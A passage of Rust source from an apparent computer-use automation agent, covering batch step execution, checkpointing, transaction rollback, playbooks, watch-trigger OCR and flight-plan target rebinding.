                        if let Some(h) = tail_pf {
                            if let Ok(Ok(Some(hit))) = tokio::time::timeout(Duration::from_millis(50), h).await {
                                prefetched_next = Some(hit);
                            }
                        }
                    }
                }
            }
            // `[W23-03]` / `[W28-03]` / `[W30-01]` Adaptive visual settle pacing + transition-safe
            // speculative next-step `target_ref` pre-resolution (`prefetch_next_target: true`).
            if let Some(stable_ms) = step.get("until_visual_stable_ms").and_then(|v| v.as_u64()).filter(|&ms| ms > 0) {
                let max_wait = step.get("timeout_ms").and_then(|v| v.as_u64()).unwrap_or(5000);
                let roi = parse_step_roi(step, &st.control);
                let seen_gen = st.control.current_steer_gen();
                let tag = wait_visual_stable_abortable(
                    crate::vision_ring::global_ring(),
                    stable_ms,
                    max_wait,
                    roi,
                    crate::interrupt::global(),
                    &st.control,
                    seen_gen,
                )
                .await;
                if tag.contains(":ok") && prefetch_next_target && idx + 1 < dyn_steps.len() {
                    let next_step = &dyn_steps[idx + 1];
                    if let Some(tref) = next_step
                        .get("target_ref")
                        .or_else(|| next_step.get("args").and_then(|a| a.get("target_ref")))
                        .and_then(|v| v.as_str())
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                    {
                        let st_pf = st.clone();
                        let tref_s = tref.to_string();
                        let next_idx = idx + 1;
                        let pf_h = tokio::task::spawn_blocking(move || {
                            if crate::privacy::global().check_frontmost_sensitive().is_some() {
                                return None;
                            }
                            let lgen = labels_generation_fingerprint(&st_pf);
                            let rect = resolve_target_ref_rect(&st_pf, &tref_s)?;
                            let seq = crate::vision_ring::global_ring()
                                .latest_meta()
                                .map(|m| m.seq)
                                .unwrap_or(0);
                            Some((next_idx, tref_s, rect, seq, lgen))
                        });
                        if let Ok(Ok(Some(hit))) = tokio::time::timeout(Duration::from_millis(50), pf_h).await {
                            prefetched_next = Some(hit);
                        }
                    }
                }
                if let Some(last_line) = lines.last_mut() {
                    last_line.push(' ');
                    last_line.push_str(&tag);
                }
            }
            if stream_queue {
                while dyn_steps.len() < BATCH_MAX_STEPS {
                    if let Some(qstep) = pop_safe_live_step(&st.control) {
                        dyn_steps.push(qstep);
                    } else {
                        break;
                    }
                }
            }
            // The action owner is the only source of evidence. A synthetic end-of-batch
            // diff from frame zero, with no AX baseline, can describe a different window.
            idx += 1;
        }
        effective_total_steps = dyn_steps.len();
        if let Some(ref mut cp) = checkpoint {
            if !failed && !steer_interrupted {
                cp.status = "completed".into();
                cp.completed_steps = completed;
                cp.updated_at = durable::now_iso();
                if let Some(ref w) = cp_writer {
                    w.enqueue(cp.clone());
                }
            }
        }
    }

    // Guarantee final durable checkpoint is atomically flushed before returning
    if let Some(w) = cp_writer.take() {
        let _ = w.flush().await;
    }

    let steered_interrupt = lines.iter().any(|line| line.starts_with("[STEER_INTERRUPT"));
    let mut sys_tx_note = String::new();
    if let Some(mut tx) = sys_tx.take() {
        if failed || steered_interrupt {
            let reason = if steered_interrupt {
                "batch_steered_interrupt"
            } else {
                "batch_step_failed"
            };
            let rep = tx.rollback(reason);
            sys_tx_note = format!(
                "[SysTx: ROLLED_BACK tx={} reason={} restored={} removed_new={} integrity={}]",
                rep.tx_id,
                rep.reason,
                rep.restored_files,
                rep.removed_new_files,
                rep.integrity_verified
            );
        } else if let Some(ref cmd) = verify_cmd {
            match crate::pilot::sys_tx::run_verify_cmd(cmd, Duration::from_secs(30)) {
                Ok(msg) => {
                    let tx_id = tx.tx_id.clone();
                    let _ = tx.commit();
                    sys_tx_note = format!("[SysTx: COMMITTED tx={tx_id} verify={msg}]");
                }
                Err(why) => {
                    let rep = tx.rollback(&why);
                    failed = true;
                    sys_tx_note = format!(
                        "[SysTx: ROLLED_BACK tx={} reason={} restored={} removed_new={} integrity={}]",
                        rep.tx_id,
                        rep.reason,
                        rep.restored_files,
                        rep.removed_new_files,
                        rep.integrity_verified
                    );
                }
            }
        } else {
            let tx_id = tx.tx_id.clone();
            let _ = tx.commit();
            sys_tx_note = format!("[SysTx: COMMITTED tx={tx_id} files={}]", tx_files.len());
        }
    }

    if subbatch_json {
        let payload = SubBatchPayload {
            __wmcp_subbatch: 1,
            steps: subbatch_results
                .into_iter()
                .enumerate()
                .map(|(i, opt)| {
                    opt.unwrap_or_else(|| SubBatchStepResult {
                        index: i,
                        ok: false,
                        ms: 0,
                        attempts: 1,
                        err: Some("step did not complete".into()),
                        preview: "step did not complete".into(),
                        raw: String::new(),
                    })
                })
                .collect(),
        };
        return serde_json::to_string(&payload).map_err(|e| e.to_string());
    }

    let total_ms = batch_start.elapsed().as_millis();
    if let Some(note)=lines.iter().find(|line|line.starts_with("[STEER_INTERRUPT")) {
        return Err(format!("Batch redirected after {completed}/{effective_total_steps} steps in {total_ms}ms. {note}"));
    }
    let mode_tag = if goal_mode {
        "goal"
    } else if auto_dag {
        "auto-dag"
    } else if parallel {
        "par"
    } else if live_chunk_plan.is_some() {
        "chunk-act"
    } else {
        "seq"
    };
    let tid_tag = task_id.as_deref().unwrap_or("ephemeral");
    let skip_note = match (skipped_resume, skipped_idem) {
        (0, 0) => String::new(),
        (r, i) => format!(" | resumed={r} idem_skipped={i}"),
    };
    let state_header = format!(
        "[State: step=#{} | computer={} | task={tid_tag} | mode={mode_tag} | done={completed}/{}{skip_note}]",
        st.control.step_count(),
        st.control.computer(),
        effective_total_steps
    );
    let pushdown_tel = if subbatches_pushed > 0 {
        format!(" | pushdown={subbatch_steps_pushed}->{subbatches_pushed}rpc")
    } else {
        String::new()
    };
    let prefetch_tel = if prefetch_next_target || speculative_prefetch_hits > 0 {
        format!(" | speculative_prefetch_hits={speculative_prefetch_hits}")
    } else {
        String::new()
    };
    let chunk_tel = if let Some(ref cp) = live_chunk_plan {
        format!(
            " | chunk_act={}win/{}bar/rtc#{}",
            cp.windows.len(),
            cp.commit_barriers,
            cp.rtc_generation
        )
    } else {
        String::new()
    };
    let timing_tel = format!(
        "{}{}{}{}",
        format_timing_telemetry(&step_times, total_ms, parallel || auto_dag),
        pushdown_tel,
        prefetch_tel,
        chunk_tel
    );
    let header = if compact {
        format!("{state_header} ({total_ms}ms{timing_tel})")
    } else {
        format!(
            "{state_header}\n{}: {completed}/{} steps succeeded in {total_ms}ms{timing_tel}{}",
            if failed { "Batch interrupted" } else { "Batch complete" },
            effective_total_steps,
            if failed { " (stopped on error)" } else { "" }
        )
    };
    let rendered_lines = match return_only.as_str() {
        "last" => lines.iter().rev().find(|l| !l.is_empty()).cloned().unwrap_or_default(),
        "errors" => {
            let errs: Vec<String> = lines.iter().filter(|l| l.contains(" FAIL ")).cloned().collect();
            if errs.is_empty() && !failed {
                format!("ALL OK ({completed}/{} steps, {total_ms}ms)", effective_total_steps)
            } else {
                errs.join("\n")
            }
        }
        _ => lines.join("\n"),
    };
    // Optional v0.9.0 post-batch UX hooks: proof_screenshot, close_agent_tabs, notify_done, 1-line receipt
    let mut proof_line = String::new();
    if !failed && a.get("proof_screenshot").and_then(|v| v.as_bool()).unwrap_or(false) {
        let mut ps_args = json!({"action": "proof_screenshot"});
        if let Some(t) = a.get("tab") { ps_args["tab"] = t.clone(); }
        if let Some(p) = a.get("port") { ps_args["port"] = p.clone(); }
        let ps_res = Box::pin(crate::tools::call(st, "Browser", ps_args)).await;
        let ps_txt = ps_res["content"][0]["text"].as_str().unwrap_or("").trim().to_string();
        if !ps_txt.is_empty() {
            proof_line = ps_txt;
        }
    }
    let mut sweep_note = String::new();
    if a.get("close_agent_tabs").and_then(|v| v.as_bool()).unwrap_or(false) {
        let sw_res = Box::pin(crate::tools::call(st, "Browser", json!({"action": "close_agent_tabs"}))).await;
        let sw_txt = sw_res["content"][0]["text"].as_str().unwrap_or("").trim().to_string();
        if !sw_txt.is_empty() {
            sweep_note = sw_txt;
        }
    }
    // v0.14.0: Auto-promote winning Batch workflow into reusable SiteMemory macro
    let mut macro_saved_note = String::new();
    if !failed {
        if let Some(mname) = a.get("save_macro").and_then(|v| v.as_str()).map(str::trim).filter(|s| !s.is_empty()) {
            let steps_vec = steps.to_vec();
            let mname_s = mname.to_string();
            if mutate_macros(&st.cfg.dir, move |macros| {
                macros.insert(mname_s, steps_vec);
                (true, ())
            })
            .is_ok()
            {
                macro_saved_note = format!(" | macro_saved={mname}");
            }
        }
    }
    // v0.14.0: Optional visual contact sheet timeline HTML at /media/<id>
    let mut timeline_note = String::new();
    if a.get("timeline").and_then(|v| v.as_bool()).unwrap_or(false) {
        let mut frames: Vec<(String, String)> = Vec::new();
        for (idx, line) in lines.iter().enumerate() {
            if let Some(pos) = line.find("/media/") {
                let tail = &line[pos..];
                let url: String = tail.chars().take_while(|c| !c.is_whitespace() && *c != ')' && *c != ']').collect();
                if !url.is_empty() {
                    frames.push((format!("Step {}", idx + 1), url));
                }
            }
        }
        if let Some(pos) = proof_line.find("/media/") {
            let tail = &proof_line[pos..];
            let url: String = tail.chars().take_while(|c| !c.is_whitespace() && *c != ')' && *c != ']').collect();
            if !url.is_empty() {
                frames.push(("End Result".into(), url));
            }
        }
        if !frames.is_empty() {
            let tid = st.media.put_timeline_html(
                &format!("Agent Timeline ({completed}/{} steps, {total_ms}ms)", effective_total_steps),
                &frames,
                Duration::from_secs(600),
            );
            timeline_note = format!(" | timeline=/media/{tid} ({} frames)", frames.len());
        }
    }
    let healed_n = lines.iter().filter(|l| l.contains("[auto-healed]")).count();
    let receipt_mode = a.get("receipt").and_then(|v| v.as_bool()).unwrap_or(false);
    let receipt_line = format!(
        "[Receipt] {} | {completed}/{} steps | {total_ms}ms{timing_tel} | healed={healed_n}{}{}{}",
        st.control.computer(),
        effective_total_steps,
        if proof_line.is_empty() { String::new() } else { format!(" | {}", proof_line.replace('\n', " ")) },
        timeline_note,
        macro_saved_note
    );
    if a.get("notify_done").and_then(|v| v.as_bool()).unwrap_or(false) {
        let title = if failed { "Agent task needs attention" } else { "Agent task complete" };
        let msg = crate::util::truncate_chars(&receipt_line, 160);
        #[cfg(not(any(target_os = "macos", windows)))]
        let _ = (title, msg);
        #[cfg(target_os = "macos")]
        {
            let script = format!(
                "display notification {} with title {}",
                serde_json::to_string(&msg).unwrap_or_else(|_| "\"Done\"".into()),
                serde_json::to_string(title).unwrap_or_else(|_| "\"Agent\"".into())
            );
            let _ = std::process::Command::new("osascript").args(["-e", &script]).spawn();
        }
        #[cfg(windows)]
        {
            let _ = Box::pin(crate::tools::call(st, "Notification", json!({"title": title, "message": msg}))).await;
        }
    }

    if receipt_mode && !failed {
        let mut out = receipt_line;
        if !sweep_note.is_empty() {
            out.push('\n');
            out.push_str(&sweep_note);
        }
        if !sys_tx_note.is_empty() {
            out.push('\n');
            out.push_str(&sys_tx_note);
        }
        return Ok(out);
    }

    let mut body = format!("{header}\n{rendered_lines}");
    if !proof_line.is_empty() {
        body.push('\n');
        body.push_str(&proof_line);
    }
    if !sweep_note.is_empty() {
        body.push('\n');
        body.push_str(&sweep_note);
    }
    if !sys_tx_note.is_empty() {
        body.push('\n');
        body.push_str(&sys_tx_note);
    }
    if failed {
        Err(body)
    } else {
        Ok(body)
    }
}


fn expand_playbook(name: &str, a: &Value) -> Result<Vec<Value>, String> {
    let url = a.get("url").and_then(|v| v.as_str()).unwrap_or("");
    match name.to_ascii_lowercase().as_str() {
        "fleet_health" => Ok(vec![
            json!({"tool": "PowerShell", "args": {"command": "hostname"}}),
            json!({"tool": "SiteMemory", "args": {"action": "selftest"}}),
        ]),
        "open_and_read" => {
            if url.is_empty() {
                return Err("Playbook 'open_and_read' requires 'url'".into());
            }
            Ok(vec![
                json!({"tool": "Browser", "args": {"action": "open", "url": url, "after_read": true}}),
                json!({"tool": "Browser", "args": {"action": "dismiss_blockers"}, "on_error": "continue"}),
                json!({"tool": "Browser", "args": {"action": "smart_read", "compact": true}}),
            ])
        }
        "sign_in_and_read" => {
            if url.is_empty() {
                return Err("Playbook 'sign_in_and_read' requires 'url'".into());
            }
            Ok(vec![
                json!({"tool": "Browser", "args": {"action": "open", "url": url, "after_read": true}}),
                json!({"tool": "Browser", "args": {"action": "autofill_login", "submit": true, "after_read": true}, "on_login": true, "on_error": "continue"}),
                json!({"tool": "Browser", "args": {"action": "smart_read", "compact": true}}),
            ])
        }
        other => Err(format!("Unknown Batch playbook '{other}'. Built-in playbooks: fleet_health, open_and_read, sign_in_and_read")),
    }
}

fn check_step_condition(step: &Value, last_output: &str, vars: &BTreeMap<String, String>) -> Option<String> {
    let hay = if let Some(vk) = step.get("if_var").and_then(|v| v.as_str()) {
        vars.get(vk).map(|s| s.as_str()).unwrap_or("")
    } else {
        last_output
    };
    let hay_l = hay.to_ascii_lowercase();
    if step.get("on_login").and_then(|v| v.as_bool()).unwrap_or(false) {
        let is_login = hay_l.contains(r#""has_login_form":true"#)
            || hay_l.contains(r#""has_login_form": true"#)
            || hay_l.contains("sign in")
            || hay_l.contains("log in");
        if !is_login {
            return Some("on_login=false".into());
        }
    }
    if let Some(want) = step.get("if_contains").and_then(|v| v.as_str()) {
        if !hay_l.contains(&want.to_ascii_lowercase()) {
            return Some(format!("if_contains '{want}' not matched"));
        }
    }
    if let Some(forbid) = step.get("if_not_contains").and_then(|v| v.as_str()) {
        if hay_l.contains(&forbid.to_ascii_lowercase()) {
            return Some(format!("if_not_contains '{forbid}' matched"));
        }
    }
    None
}

async fn dispatch_step_tool(st: &Arc<AppState>, tool: &str, mut args: Value, step: &Value) -> Value {
    // The name is routing, never a tool argument, whichever place carried it.
    let in_args = args.as_object_mut().and_then(|o| o.remove("computer"));
    let step_comp = step.get("computer").and_then(|v| v.as_str()).map(String::from).or_else(|| in_args?.as_str().map(String::from));
    if let (Some(h), Some(comp)) = (crate::client::reach(st), step_comp.as_deref()) {
        return match h.resolve(Some(comp)) {
            Err(e) => crate::hub::err_result(&e),
            Ok(crate::hub::Target::Local) => crate::tools::call(st, tool, args).await,
            Ok(crate::hub::Target::Remote(node)) => {
                let r = h.forward(&node, tool, args).await;
                crate::hub::label_result(r, &node.name)
            }
        };
    }
    crate::tools::call(st, tool, args).await
}

/// `[W21-02]` Races `VisionRing::wait_for_change` against `AbortFlag` and live `steer_rx`,
/// returning an observable receipt suffix (`[visual_change: seq=.. dirty=..]`, `[visual_change: timeout]`,
/// or `[visual_change: aborted]`/`[visual_change: steered]`).
/// `[W21-03]` Waits for human takeover quiescence for `quiescence_ms`, never resuming if `PrivacyGuard`
/// trips or `AbortFlag` (`STOP` / double-Esc) fires, and computes a compact SIMD `HumanTakeoverDelta`
/// (dirty tile count + bounding box + foreground app delta) for zero-token handoff on resume.
/// `[W33-01]` 150 ms TTL zero-AX-IPC frontmost application name cache so parallel batches
/// never serialize Tokio workers on per-step Accessibility/EnumWindows/subprocess IPC.
static FRONTMOST_APP_CACHE: std::sync::OnceLock<std::sync::Mutex<Option<(Instant, Option<String>)>>> =
    std::sync::OnceLock::new();

/// `[W35-01]` Immediately invalidates the 150ms frontmost-app cache after focus-changing actions.
pub(crate) fn invalidate_frontmost_app_cache() {
    let cache = FRONTMOST_APP_CACHE.get_or_init(|| std::sync::Mutex::new(None));
    if let Ok(mut g) = cache.lock() {
        *g = None;
    }
}

#[cfg(test)]
pub(crate) fn seed_frontmost_app_cache_for_test(val: Option<String>) {
    let cache = FRONTMOST_APP_CACHE.get_or_init(|| std::sync::Mutex::new(None));
    if let Ok(mut g) = cache.lock() {
        *g = Some((Instant::now(), val));
    }
}

pub(crate) fn current_frontmost_app_opt() -> Option<String> {
    let cache = FRONTMOST_APP_CACHE.get_or_init(|| std::sync::Mutex::new(None));
    if let Ok(g) = cache.lock() {
        if let Some((ts, ref val)) = *g {
            if ts.elapsed() < Duration::from_millis(150) {
                return val.clone();
            }
        }
    }
    let fresh = {
        #[cfg(target_os = "macos")]
        {
            crate::mac::sys::frontmost_app_name_cg()
        }
        #[cfg(target_os = "windows")]
        {
            crate::desktop::foreground_process_stem()
        }
        #[cfg(target_os = "linux")]
        {
            let s = crate::linux::tools::active_window_app_name();
            if s.is_empty() { None } else { Some(s) }
        }
    };
    if let Ok(mut g) = cache.lock() {
        *g = Some((Instant::now(), fresh.clone()));
    }
    fresh
}

/// Uncached tri-OS frontmost app lookup for Zero-Gap focus-hijack fences (`v0.91.0`).
pub(crate) fn current_frontmost_app_uncached_opt() -> Option<String> {
    #[cfg(target_os = "macos")]
    {
        crate::mac::sys::frontmost_app_name_cg()
    }
    #[cfg(target_os = "windows")]
    {
        crate::desktop::foreground_process_stem()
    }
    #[cfg(target_os = "linux")]
    {
        let s = crate::linux::tools::active_window_app_name();
        if s.is_empty() { None } else { Some(s) }
    }
}

/// `[W35-03]` Lightweight tri-OS active window title getter for zero-token `watch_trigger(expect_window_title=...)`.
pub(crate) fn current_active_window_title_opt() -> Option<String> {
    #[cfg(target_os = "macos")]
    {
        if let Some(pid) = crate::mac::sys::front_pid() {
            let cg = crate::mac::sys::windows_cg_only();
            if let Some(w) = cg.iter().find(|w| w.pid == pid && !w.title.trim().is_empty()) {
                return Some(w.title.clone());
            }
        }
        crate::mac::sys::focused_window_light()
            .map(|w| w.title)
            .filter(|t| !t.trim().is_empty())
    }
    #[cfg(target_os = "windows")]
    {
        let fg = crate::desktop::foreground()?;
        let t = crate::desktop::window_text(windows::Win32::Foundation::HWND(fg as *mut _));
        if t.trim().is_empty() { None } else { Some(t) }
    }
    #[cfg(target_os = "linux")]
    {
        crate::linux::tools::active_window_title()
    }
}

pub(crate) fn clear_flight_plan_overlay_tags(st: &Arc<AppState>, tags: &[String]) {
    if tags.is_empty() {
        return;
    }
    #[cfg(target_os = "macos")]
    {
        for tag in tags {
            st.overlay.notify_annotation(crate::mac::overlay::AnnotationSpec {
                shape: "clear".into(),
                x: 0.0,
                y: 0.0,
                w: 0.0,
                h: 0.0,
                x2: 0.0,
                y2: 0.0,
                radius: 0.0,
                text: None,
                color: None,
                ttl_ms: None,
                tag: None,
                clear_tag: Some(tag.clone()),
                replace_tag: false,
                dim_background: false,
                anchor_track: false,
                anchor_window_id: None,
                anchor_origin: None,
            });
        }
    }
    #[cfg(windows)]
    {
        for tag in tags {
            st.overlay.clear_annotations_by_tag(tag);
        }
    }
    #[cfg(target_os = "linux")]
    {
        let _ = tags;
        st.overlay.clear_status_badge();
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum WatchOcrResult {
    Matched,
    NotMatched,
    Unavailable,
}

/// `[W35-03]` Evaluates multi-condition `watch_trigger` predicates (`any` vs `all`).
pub(crate) fn evaluate_watch_predicates(
    match_mode_any: bool,
    app_ok: Option<bool>,
    title_ok: Option<bool>,
    ocr_ok: Option<bool>,
    visual_changed: bool,
) -> bool {
    let mut active: Vec<bool> = Vec::with_capacity(3);
    if let Some(v) = app_ok {
        active.push(v);
    }
    if let Some(v) = title_ok {
        active.push(v);
    }
    if let Some(v) = ocr_ok {
        active.push(v);
    }
    if active.is_empty() {
        return visual_changed;
    }
    if match_mode_any {
        active.into_iter().any(|v| v)
    } else {
        active.into_iter().all(|v| v)
    }
}

/// `[W35-03]` Computes Euclidean pixel drift between preview and live target coordinates.
pub(crate) fn compute_target_drift_px(preview_loc: [i32; 2], current_loc: [i32; 2]) -> f64 {
    let dx = (current_loc[0] - preview_loc[0]) as f64;
    let dy = (current_loc[1] - preview_loc[1]) as f64;
    (dx * dx + dy * dy).sqrt()
}

/// `[W35-03]` Verifies pre-commit flight-plan targets against live resolution:
/// auto-rebinds steps within `<= max_drift_px` and reports any missing or over-drifted steps.
pub(crate) fn verify_and_rebind_flight_plan_targets<F>(
    steps: &mut [Value],
    snapshots: &[crate::control::FlightPlanTargetSnapshot],
    max_drift_px: i32,
    mut resolve_fn: F,
) -> (usize, Vec<Value>)
where
    F: FnMut(&str) -> Option<[i32; 2]>,
{
    let mut rebound = 0usize;
    let mut drifted: Vec<Value> = Vec::new();
    for snap in snapshots {
        let Some(ref tref) = snap.target_ref else {
            continue;
        };
        match resolve_fn(tref) {
            Some(fresh_loc) => {
                let drift = compute_target_drift_px(snap.preview_loc, fresh_loc);
                if drift <= max_drift_px as f64 {
                    if fresh_loc != snap.preview_loc {
                        if let Some(step) = steps.get_mut(snap.step_index) {
                            if let Some(obj) = step.as_object_mut() {
                                let args_val = obj.entry("args").or_insert_with(|| json!({}));
                                if let Some(aobj) = args_val.as_object_mut() {
                                    aobj.insert("loc".into(), json!([fresh_loc[0], fresh_loc[1]]));
                                    rebound += 1;
                                }
                            }
                        }
                    }
                } else {
                    drifted.push(json!({
                        "step": snap.step_index + 1,
                        "target_ref": tref,
                        "preview_loc": snap.preview_loc,
                        "current_loc": fresh_loc,
                        "drift_px": (drift * 10.0).round() / 10.0,
                        "reason": "exceeded_max_drift_px",
                    }));
                }
            }
            None => {
                drifted.push(json!({
                    "step": snap.step_index + 1,
                    "target_ref": tref,
                    "preview_loc": snap.preview_loc,
                    "current_loc": null,
                    "drift_px": null,
                    "reason": "target_disappeared",
                }));
            }
        }
    }
    (rebound, drifted)
}

/// `[W35-01]` / `[W35-02]` Tri-OS live cropped OCR for `watch_trigger(expect_ocr=...)`.
/// Strictly enforces `region` when supplied (never falls through to full-screen on miss).
pub(crate) fn check_watch_trigger_ocr(needle_low: &str, region: Option<[i32; 4]>) -> WatchOcrResult {
    let ring = crate::vision_ring::global_ring();
    #[cfg(target_os = "macos")]
    {
        match crate::mac::look::watch_trigger_ocr_fresh(ring, region, 140) {
            Ok(text) => {
                if text.to_ascii_lowercase().contains(needle_low) {
                    WatchOcrResult::Matched
                } else {
                    WatchOcrResult::NotMatched
                }
            }
            Err(_) => WatchOcrResult::Unavailable,
        }
    }
    #[cfg(target_os = "windows")]
    {
        let Some((meta, arc)) = ring.latest_arc_if_fresh(2_000) else {
            return WatchOcrResult::NotMatched;
        };
        let s = meta.scale.clamp(0.5, 4.0);
        let region_px = region.and_then(|[bx, by, bw, bh]| {
            if bw <= 0 || bh <= 0 {
                return None;
            }
            let x0 = (((bx - meta.origin_x) as f64) * s).floor().max(0.0) as u32;
            let y0 = (((by - meta.origin_y) as f64) * s).floor().max(0.0) as u32;
            let cw = ((bw as f64) * s).ceil().max(1.0) as u32;
            let ch = ((bh as f64) * s).ceil().max(1.0) as u32;
            Some([x0, y0, cw, ch])
        });
        match crate::ocr::Ocr::recognize_bgra_region(arc.as_slice(), meta.width, meta.height, region_px) {
            Ok(text) => {
                if text.to_ascii_lowercase().contains(needle_low) {
                    WatchOcrResult::Matched
                } else {
                    WatchOcrResult::NotMatched
                }
            }
            Err(_) => WatchOcrResult::Unavailable,
        }
    }
    #[cfg(target_os = "linux")]
    {
        let Some((meta, arc)) = ring.latest_arc_if_fresh(2_000) else {
            return WatchOcrResult::NotMatched;
        };
        let s = meta.scale.clamp(0.5, 4.0);
        let region_px = region.and_then(|[bx, by, bw, bh]| {
            if bw <= 0 || bh <= 0 {
                return None;
            }
            let x0 = (((bx - meta.origin_x) as f64) * s).floor().max(0.0) as u32;
            let y0 = (((by - meta.origin_y) as f64) * s).floor().max(0.0) as u32;
            let cw = ((bw as f64) * s).ceil().max(1.0) as u32;
            let ch = ((bh as f64) * s).ceil().max(1.0) as u32;
            Some([x0, y0, cw, ch])
        });
        match crate::linux::tools::watch_trigger_ocr_bgra(arc.as_slice(), meta.width, meta.height, region_px) {
            Ok(text) => {
                if text.to_ascii_lowercase().contains(needle_low) {
                    WatchOcrResult::Matched
                } else {
                    WatchOcrResult::NotMatched
                }
            }
            Err(_) => WatchOcrResult::Unavailable,
        }
    }
}

pub(crate) fn sanitize_portable_cp_id(raw: &str) -> Result<String, String> {
    let cleaned: String = raw
        .trim()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '-' || c == '_' { c } else { '_' })
        .collect();
    if cleaned.is_empty() || cleaned.len() > 80 {
        return Err("Invalid checkpoint_id (must be 1..=80 safe characters).".into());
    }
    Ok(cleaned)
}

static CP_TMP_SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

pub(crate) fn save_portable_checkpoint_disk(cfg_dir: &std::path::Path, cp: &crate::control::PortableCheckpoint) -> Result<(), String> {
    let dir = cfg_dir.join("checkpoints");
    std::fs::create_dir_all(&dir).map_err(|e| format!("Failed creating checkpoints dir: {e}"))?;
    let path = dir.join(format!("{}.json", cp.id));
    // `[W33-03]` Ephemeral clipboard_text is strictly RAM-only and must never be persisted to disk.
    let mut disk_cp = cp.clone();
    disk_cp.redact_ephemeral_fields();
    let payload = serde_json::to_vec_pretty(&disk_cp).map_err(|e| e.to_string())?;
    let seq = CP_TMP_SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let tmp = dir.join(format!(".{}.{}.{}.tmp", cp.id, std::process::id(), seq));
    {
        let mut opts = std::fs::OpenOptions::new();
        opts.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            opts.mode(0o600);
        }
        use std::io::Write;
        let mut f = opts.open(&tmp).map_err(|e| format!("Failed writing checkpoint tmp: {e}"))?;
        f.write_all(&payload).map_err(|e| format!("Failed writing checkpoint bytes: {e}"))?;
    }
    std::fs::rename(&tmp, &path).map_err(|e| {
        let _ = std::fs::remove_file(&tmp);
        format!("Failed committing checkpoint: {e}")
    })?;
    Ok(())
}

pub(crate) fn load_portable_checkpoint_disk(cfg_dir: &std::path::Path, id: &str) -> Option<crate::control::PortableCheckpoint> {
    let path = cfg_dir.join("checkpoints").join(format!("{id}.json"));
    let data = std::fs::read(&path).ok()?;
    serde_json::from_slice(&data).ok()
}

/// `[W27-01]` Lists all persisted `<cfg_dir>/checkpoints/*.json` files so `GET /ui/checkpoints`
/// merges surviving disk checkpoints with RAM checkpoints after hub/spoke restarts.
pub(crate) fn list_portable_checkpoints_disk(cfg_dir: &std::path::Path) -> Vec<crate::control::PortableCheckpoint> {
    let dir = cfg_dir.join("checkpoints");
    let Ok(rd) = std::fs::read_dir(&dir) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for entry in rd.flatten() {
        let p = entry.path();
        if p.extension().and_then(|e| e.to_str()) == Some("json") {
            if let Ok(data) = std::fs::read(&p) {
                if let Ok(cp) = serde_json::from_slice::<crate::control::PortableCheckpoint>(&data) {
                    out.push(cp);
                }
            }
        }
    }
    out.sort_by(|a, b| b.created_at_ms.cmp(&a.created_at_ms));
    out
}

/// `[W27-01]` Computes the 0-based start index for `checkpoint_resume(execute=true)`:
/// `completed_step_index` is the 0-based index of the last completed step, so execution resumes at
/// `completed_step_index + 1` unless an explicit `resume_from_step` override is provided.
/// `[W29-02]` Unions explicit `cp.target_refs` with any `target_ref`/`label` strings on `rem_steps`
/// so cross-machine `checkpoint_resume` self-heals even when `cp.target_refs` was omitted at save time.
/// `[W29-03]` Formats a concise live step narration caption for native overlay & SessionStream.
pub(crate) fn format_step_narration(
    step_num: usize,
    total_steps: usize,
    tool: &str,
    target: Option<&str>,
    outcome: &str,
    elapsed_ms: u64,
) -> String {
    let tgt = target
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .map(|s| format!(" '{}'", crate::util::truncate_chars(s, 40)))
        .unwrap_or_default();
    format!("Step {step_num}/{total_steps}: {tool}{tgt} -> {outcome} ({elapsed_ms}ms)")
}

/// `[W31-P0]` Returns true only for UI-mutating interactive steps that benefit from post-step settle pacing.
/// Non-mutating / `Wait(0)` / read-only / diagnostic steps NEVER sleep on `settle_pacing_ms()`.
pub(crate) fn step_is_ui_mutating(tool: &str, step_args: &Value) -> bool {
    match tool {
        "Click" | "Type" | "Shortcut" | "Scroll" | "Move" | "MultiEdit" | "MultiSelect" | "App" => true,
        "Browser" => {
            let act = step_args
                .get("action")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase();
            matches!(
                act.as_str(),
                "click"
                    | "type"
                    | "fill"
                    | "press"
                    | "navigate"
                    | "goto"
                    | "submit"
                    | "select"
                    | "scroll"
                    | "close"
                    | "new_tab"
                    | "open"
                    | "eval"
                    | "exec"
                    | "js"
                    | "back"
                    | "forward"
                    | "reload"
                    | "upload"
                    | "drag"
            )
        }
        _ => false,
    }
}

/// `[W31-03]` Deterministic Dry-Run Flight-Plan Preview with native overlay ghost target rings & arrows.
fn run_batch_dry_run_preview(st: &Arc<AppState>, a: &Value, steps: &[Value]) -> Result<String, String> {
    let preview_ttl_ms = a
        .get("preview_ttl_ms")
        .and_then(|v| v.as_u64())
        .unwrap_or(5_000)
        .clamp(500, 30_000);
    let mut resolved_steps: Vec<Value> = Vec::with_capacity(steps.len());
    let mut pre_resolved_exec_steps: Vec<Value> = Vec::with_capacity(steps.len());
    let mut unresolved_refs: Vec<Value> = Vec::new();
    let mut guardrail_verdicts: Vec<Value> = Vec::new();
    let mut trajectory_points: Vec<(usize, i32, i32, String)> = Vec::new();
    let mut preview_targets: Vec<crate::control::FlightPlanTargetSnapshot> = Vec::new();
    let mut has_denied_guardrail = false;
    let mut estimated_ms: u64 = 0;
    let has_guardrails = crate::safety_gate::global_gate().has_guardrail_rules();

    for (idx, step) in steps.iter().enumerate() {
        let tool = step.get("tool").and_then(|v| v.as_str()).unwrap_or("Unknown");
        let step_args = step.get("args").cloned().unwrap_or_else(|| json!({}));
        let target_ref = step_args
            .get("target_ref")
            .or_else(|| step_args.get("label"))
            .or_else(|| step.get("target_ref"))
            .or_else(|| step.get("label"))
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string);
        let explicit_loc = step_args
            .get("loc")
            .or_else(|| step.get("loc"))
            .and_then(|v| v.as_array())
            .and_then(|arr| {
                if arr.len() >= 2 {
                    Some([arr[0].as_i64()? as i32, arr[1].as_i64()? as i32])
                } else {
                    None
                }
            });
        let resolved_loc = explicit_loc.or_else(|| {
            target_ref
                .as_deref()
